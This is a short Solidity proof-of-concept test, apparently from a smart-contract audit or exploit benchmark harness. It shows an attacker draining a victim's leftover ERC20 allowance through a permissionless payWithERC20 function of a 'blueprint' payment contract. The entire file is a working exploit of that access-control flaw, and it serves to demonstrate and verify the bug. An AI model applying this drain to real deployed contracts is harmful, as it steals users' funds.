// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9104_L09_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        // Attacker drains the victim's residual ERC20 allowance via the
        // permissionless Payment.payWithERC20 entry point.
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 1e18, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), 1e18, "attacker did not drain residual allowance");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        mockToken.mint(VICTIM, 1000e18);
        vm.startPrank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);
        blueprint.userTopUp(address(mockToken), 999e18);
        vm.stopPrank();
    }
}
